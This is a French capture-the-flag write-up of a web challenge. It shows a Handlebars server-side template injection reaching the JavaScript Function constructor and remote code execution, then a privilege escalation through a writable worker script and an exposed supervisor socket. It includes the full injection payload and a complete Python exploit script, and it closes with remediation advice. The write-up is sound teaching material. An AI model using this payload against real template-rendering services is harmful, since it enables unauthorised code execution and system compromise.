---
title: "Hack The Holidays CTF 2026 : Scribe (Web, SSTI Handlebars)"
description: "Un moteur de template annoncé sans danger, jusqu'à l'exécution de code et l'élévation de privilèges."
date: 2026-12-28 22:00:00 +0000
categories: [Writeups, Hack The Holidays CTF 2026]
hidden: true
tags: [ctf, hacktheholidays, web, ssti, rce, handlebars, privilege-escalation]
---

## Résumé du challenge

| Attribut | Détails |
|:---|:---|
| **Événement** | [Hack The Holidays CTF 2026](https://peshawarpentesters.org/) |
| **Catégorie** | Web / Server-Side Template Injection (SSTI) |
| **Difficulté** | Hard (450 pts) |
| **Plateforme** | WebVerse Labs |
| **Flag** | `WEBVERSE{8018b8d6266d8b8e2faf9b811cbffa90}` |
| **Résolu par** | **0xR3v3ng3r** |

---

### Injection de template côté serveur (Handlebars), puis élévation de privilège

**Présentation.** Scribe est un outil de base de connaissances (help-center) : on écrit des articles, on les range dans des collections, et on prévisualise le rendu public de la documentation. Ce genre de fonctionnalité, la prévisualisation d'un contenu fourni par l'utilisateur, attire l'oeil d'un pentester, parce que « prévisualiser » veut souvent dire « passer mon texte dans un moteur de rendu côté serveur ».

**Reconnaissance.** Le site expose trois zones : `/` (la liste des articles, 7 articles et 4 collections), `/help` (le help-center public) et `/docs`, une page « Preview guide » qui décrit le moteur de template lui-même.

![Preview guide](/assets/img/posts/hack-the-holidays-2026/scribe/fig1_docs.png){: .shadow .rounded-10 }

Deux informations capitales. D'abord, chaque article est un template : on peut y insérer des merge fields comme {% raw %}`{{customer.name}}`, `{{plan}}`, `{{product}}`{% endraw %}, que le serveur remplace au rendu. Ensuite, la page affirme que Scribe utilise un « logicless template language ... there is nothing to evaluate, so rendering an article is never more dangerous than printing text. » C'est une promesse de sécurité, et en CTF, quand un site affirme bien fort « c'est sûr, il n'y a rien à évaluer », c'est presque toujours une invitation à prouver le contraire. La syntaxe {% raw %}`{{ ... }}`{% endraw %} est caractéristique de la famille Mustache / Handlebars.

En ouvrant l'éditeur d'un article (`/articles/a1/edit`), le JavaScript de la page montre que le bouton d'aperçu en direct envoie :

```js
fetch("/preview", {
  method: "POST",
  headers: { "Content-Type": "application/json" },
  body: JSON.stringify({ id: "a1", body: ta.value }),
});
```

Voilà le point d'injection : `POST /preview` avec un JSON `{id, body}`, où `body` est rendu côté serveur.

**Identifier le moteur.** Avant d'exploiter on identifie le moteur, car le payload en dépend. Une expression piège renvoie une erreur signée :

![Fingerprint](/assets/img/posts/hack-the-holidays-2026/scribe/fig2_fingerprint.png){: .shadow .rounded-10 }

{% raw %}
```
Parse error on line 1:
X{{7*7}}X
---^
Expecting 'ID','STRING','NUMBER','BOOLEAN','UNDEFINED','NULL','DATA', got 'INVALID'
```
{% endraw %}

Ce texte d'erreur est exactement celui du parseur de **Handlebars.js**, le moteur de template le plus répandu côté Node.js. On a donc du Handlebars dans un process Node.js. Handlebars se présente comme « logicless », mais cela ne veut pas dire qu'on ne peut pas s'en échapper : depuis des années, il est connu pour une technique de SSTI qui remonte jusqu'au constructeur `Function` de JavaScript, l'équivalent d'un `eval()`.

**De l'injection de template au code JavaScript.** En JavaScript, l'exécution de code arbitraire à partir d'une chaîne passe par le constructeur `Function` : `Function("return ...")()` crée et exécute une fonction. Pour y arriver depuis Handlebars, on remonte la chaîne des prototypes : `objet.constructor` donne `Object`, puis `Object.constructor` donne `Function`. Les versions récentes bloquent l'accès direct à `constructor`, `__proto__` et `prototype` via un simple {% raw %}`{{this.constructor}}`{% endraw %}, donc on teste le helper `lookup`, qui sert normalement à lire une propriété dynamiquement :

![lookup constructor](/assets/img/posts/hack-the-holidays-2026/scribe/fig3_lookup.png){: .shadow .rounded-10 }

{% raw %}
```
{{lookup this "constructor"}}  =>  function Object() { [native code] }
```
{% endraw %}

Le helper `lookup` n'est pas filtré : il nous rend `Object`. En l'appliquant deux fois, {% raw %}`lookup (lookup this "constructor") "constructor"`{% endraw %}, on obtient le constructeur `Function`, notre `eval()`.

Second obstacle : si on appelle naïvement {% raw %}`{{Fn "return 7"}}`{% endraw %}, Handlebars considère `Fn` comme un helper et lui ajoute automatiquement un objet `options` en dernier argument, d'où `Function("return 7", options)` ; Handlebars prend le dernier argument comme corps de la fonction et `String(options)` vaut `"[object Object]"`, une erreur de syntaxe. La parade classique construit soi-même le tableau d'arguments et appelle le constructeur via `.apply`, le célèbre payload « push/pop/apply » de Handlebars :

{% raw %}
```handlebars
{{#with "s" as |string|}}{{#with "e"}}
  {{#with split as |conslist|}}
    {{this.pop}}
    {{this.push (lookup string.sub "constructor")}}   {{!-- conslist = [Function] --}}
    {{this.pop}}
    {{#with string.split as |codelist|}}
      {{this.pop}}
      {{this.push "MON_CODE_JS"}}                      {{!-- codelist = [code] --}}
      {{this.pop}}
      {{#each conslist}}
        {{#with (string.sub.apply 0 codelist)}}         {{!-- Function.apply(0,[code]) --}}
          {{this}}
        {{/with}}
      {{/each}}
    {{/with}}
  {{/with}}
{{/with}}{{/with}}
```
{% endraw %}

Avec `return require('child_process').execSync('id').toString();`, le serveur répond `require is not defined` : `require` n'est pas une variable globale dans une fonction créée par `Function`. Mais `process` l'est, on passe donc par `process.mainModule.require('child_process')` :

![RCE](/assets/img/posts/hack-the-holidays-2026/scribe/fig4_rce.png){: .shadow .rounded-10 }

```
id  ->  uid=1101(scribe) gid=999(scribe) groups=999(scribe)
```

RCE confirmée : on exécute des commandes système dans le conteneur, sous l'utilisateur `scribe`.

**Le mur des permissions.** La racine contient bien le flag, mais il appartient à `deploy` en `0600` :

```
ls -la /
-rw------- 1 deploy deploy   43 flag.txt      <-- 0600, proprietaire deploy
-rwxr-xr-x 1 root   root    519 entrypoint.sh
```

Nous sommes `scribe`, donc `cat /flag.txt` renvoie Permission denied. Il faut élever nos privilèges de `scribe` vers `deploy`. L'inspection de `/opt/scribe` et de la configuration supervisord révèle le vecteur :

![Vecteur de privesc](/assets/img/posts/hack-the-holidays-2026/scribe/fig5_privesc.png){: .shadow .rounded-10 }

```ini
[program:publisher]
command=/opt/scribe/publisher.sh
user=deploy                      ; tourne en tant que DEPLOY

[unix_http_server]
file=/var/run/supervisor.sock
chmod=0770
chown=root:scribe                ; socket accessible au groupe scribe
```

L'élévation est élégante : `/opt/scribe/publisher.sh` est écrit par `scribe` (nous) mais exécuté par le programme `publisher` sous `deploy`, et la socket de contrôle de supervisor est en `root:scribe` / `0770`, donc le groupe `scribe` peut piloter supervisor et redémarrer un programme.

**Élévation de privilège et capture du flag.** Le plan : réécrire `publisher.sh` pour qu'il copie le flag vers un emplacement lisible par tous (`cp /flag.txt /tmp/scribeflag.txt ; chmod 644 /tmp/scribeflag.txt`), redémarrer le programme `publisher` via la socket supervisor (XML-RPC `supervisor.stopProcess` puis `supervisor.startProcess`), le laisser s'exécuter sous `deploy`, lire le flag et le recopier.

![Lecture du flag](/assets/img/posts/hack-the-holidays-2026/scribe/fig6_flag.png){: .shadow .rounded-10 }

```
cat /tmp/pubid.txt  ->  uid=1102(deploy) gid=1102(deploy) groups=1102(deploy)
```

**Flag :** `WEBVERSE{8018b8d6266d8b8e2faf9b811cbffa90}`

### Exploit final (script A vers Z)

Le script complet est dans `exploit.py`. Il enchaîne : fingerprint, primitive RCE Handlebars, réécriture de `publisher.sh`, redémarrage via la socket supervisor, lecture du flag.

```bash
python exploit.py https://<instance>.mystery-challenges.webverselabs-pro.com
```

{% raw %}
```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Exploit A-Z - Challenge "Scribe" (Hack The Holiday's 2026, HARD, 450 pts)
-------------------------------------------------------------------------
Chaine : SSTI Handlebars (preview d'article) -> RCE dans le process Node
         -> elevation de privilege (scribe -> deploy) via publisher.sh
         -> lecture de /flag.txt (0600 deploy).

Usage : python exploit.py https://<instance>.mystery-challenges.webverselabs-pro.com
"""
import sys, json, base64, requests

BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://localhost:3000"
S = requests.Session()

def preview(body):
    """Rend un template d'article cote serveur et renvoie le HTML produit."""
    r = S.post(BASE + "/preview",
               headers={"Content-Type": "application/json"},
               data=json.dumps({"id": "a1", "body": body}), timeout=30)
    # on nettoie le HTML pour ne garder que le texte rendu
    t = r.text
    for a, b in [("&#x3D;", "="), ("&gt;", ">"), ("&lt;", "<"), ("&amp;", "&"),
                 ("&#39;", "'"), ("&quot;", '"'), ("&#x27;", "'")]:
        t = t.replace(a, b)
    import re
    t = re.sub(r"<[^>]+>", "", t)
    return t.strip()

# --- Primitive RCE : paye Handlebars qui atteint le constructeur Function ---
# L'astuce "split/apply" evite que Handlebars n'ajoute son objet 'options'
# comme argument du constructeur Function (ce qui casserait le corps).
def rce_js(js_code):
    code = "return eval(process.mainModule.require('buffer')" \
           ".Buffer.from('" + base64.b64encode(js_code.encode()).decode() + "','base64').toString());"
    code = code.replace("\\", "\\\\").replace('"', '\\"')
    payload = (
        '{{#with "s" as |string|}}{{#with "e"}}'
        '{{#with split as |conslist|}}'
        '{{this.pop}}{{this.push (lookup string.sub "constructor")}}{{this.pop}}'
        '{{#with string.split as |codelist|}}'
        '{{this.pop}}{{this.push "' + code + '"}}{{this.pop}}'
        '{{#each conslist}}{{#with (string.sub.apply 0 codelist)}}{{this}}{{/with}}{{/each}}'
        '{{/with}}{{/with}}{{/with}}{{/with}}'
    )
    return preview(payload)

def rce_cmd(cmd):
    js = ("try{return process.mainModule.require('child_process')"
          ".execSync(" + json.dumps(cmd) + ",{stdio:['pipe','pipe','pipe']}).toString();}"
          "catch(e){return 'ERR:'+e.message;}")
    return rce_js(js)

def main():
    # 1) Fingerprint : {{7*7}} declenche une "Parse error" typique de Handlebars
    print("[*] Fingerprint :", preview("X{{7*7}}X")[:80])

    # 2) Preuve RCE
    print("[*] id  :", rce_cmd("id").strip())
    print("[*] flag perms :", rce_cmd("ls -l /flag.txt").strip())

    # 3) Elevation : reecrire le worker 'publisher' (ecrivable, tourne en deploy)
    sh = ("#!/bin/sh\n"
          "cp /flag.txt /tmp/scribeflag.txt 2>/dev/null\n"
          "chmod 644 /tmp/scribeflag.txt 2>/dev/null\n"
          "while true; do sleep 20; done\n")
    writer = ("var fs=process.mainModule.require('fs');"
              "fs.writeFileSync('/opt/scribe/publisher.sh'," + json.dumps(sh) + ");"
              "return 'written';")
    print("[*] publisher.sh :", rce_js(writer))

    # 4) Redemarrer 'publisher' via la socket supervisor (accessible groupe scribe)
    restart = r"""var http=process.mainModule.require('http');
function rpc(m){return new Promise(function(res){
 var xml='<?xml version="1.0"?><methodCall><methodName>'+m+
   '</methodName><params><param><value><string>publisher</string></value></param></params></methodCall>';
 var req=http.request({socketPath:'/var/run/supervisor.sock',path:'/RPC2',method:'POST',
   headers:{'Content-Type':'text/xml','Content-Length':Buffer.byteLength(xml)}},
   function(r){var b='';r.on('data',d=>b+=d);r.on('end',()=>res(b));});
 req.on('error',e=>res('ERR'+e.message));req.write(xml);req.end();});}
(async()=>{await rpc('supervisor.stopProcess');await new Promise(r=>setTimeout(r,500));
 await rpc('supervisor.startProcess');})();return 'restarted';"""
    print("[*] restart :", rce_js(restart))

    # 5) Le flag a ete copie en 0644 par le process deploy -> on le lit
    import time; time.sleep(2)
    print("[*] pubid :", rce_cmd("cat /tmp/pubid.txt 2>/dev/null").strip())
    flag = rce_cmd("cat /tmp/scribeflag.txt").strip()
    print("\n[+] FLAG :", flag)

if __name__ == "__main__":
    main()
```
{% endraw %}

### Analyse

**Le chemin d'attaque de A à Z.** Une fonctionnalité de prévisualisation d'article envoie le texte de l'utilisateur dans un moteur Handlebars rendu côté serveur ; une SSTI remonte jusqu'au constructeur `Function` de JavaScript et donne une exécution de code dans le process Node ; cette RCE, sous l'utilisateur peu privilégié `scribe`, ne peut pas lire le flag (0600 deploy), mais elle permet de réécrire `publisher.sh`, un script possédé par `scribe` mais exécuté par `deploy`, puis de le redémarrer via la socket supervisor accessible au groupe `scribe` ; le worker s'exécute alors sous `deploy`, recopie le flag en clair, et on le lit. Un champ de texte inoffensif devient une compromission complète en deux sauts : RCE puis privesc.

**La logique derrière le challenge.** La vulnérabilité centrale est une SSTI (CWE-1336 / CWE-94). Le piège pédagogique est la phrase « logicless template language ... nothing to evaluate » : vraie sur le papier (Handlebars n'évalue pas `7*7`), mais fausse en pratique car le moteur vit dans un environnement JavaScript où tout objet donne accès, par sa chaîne de prototypes, au constructeur `Function`, donc à un `eval`. Le filtrage de `constructor` ajouté par Handlebars est contourné par le helper `lookup`, et l'injection de l'objet `options` par la construction manuelle du tableau d'arguments et l'appel via `.apply`. La seconde moitié du challenge illustre une défense en profondeur mal appliquée : on a isolé le flag dans un compte séparé (`deploy`) et fait tourner l'app sous un compte restreint (`scribe`), mais on a laissé un script appartenant à `scribe` être exécuté par `deploy`, et ouvert la socket d'administration de supervisor au groupe applicatif. Ces deux « petites » erreurs de configuration transforment un simple compte applicatif en pont vers le compte privilégié.

**Comment corriger les failles.** La priorité est la SSTI : il ne faut jamais rendre un template Handlebars dont le corps provient de l'utilisateur. On laisse l'utilisateur ne fournir que des données et on contrôle le template côté serveur, ou on utilise des merge fields sur liste blanche (remplacement de chaînes {% raw %}`{{customer.name}}`{% endraw %} par de simples valeurs, sans `Handlebars.compile` sur du texte attaquant). À défaut, exécuter le rendu dans un vrai sandbox JavaScript (`isolated-vm` dûment configuré, sans accès à `process`/`require`). En défense en profondeur, corriger la chaîne de privesc : un script exécuté par `deploy` ne doit jamais être modifiable par `scribe` (fichier `publisher.sh` possédé par `deploy`/`root`, en `0755`), et la socket de contrôle de supervisor ne doit pas être accessible au groupe applicatif (`chown root:root`, `chmod 0700`), afin qu'une RCE sous `scribe` ne puisse ni réécrire le worker ni le redémarrer. Enfin, un secret ne doit pas dépendre uniquement des permissions de fichier : l'injecter via une variable d'environnement d'un service isolé, inaccessible depuis le process applicatif, aurait brisé la chaîne.

---

*Challenge résolu par **0xR3v3ng3r***
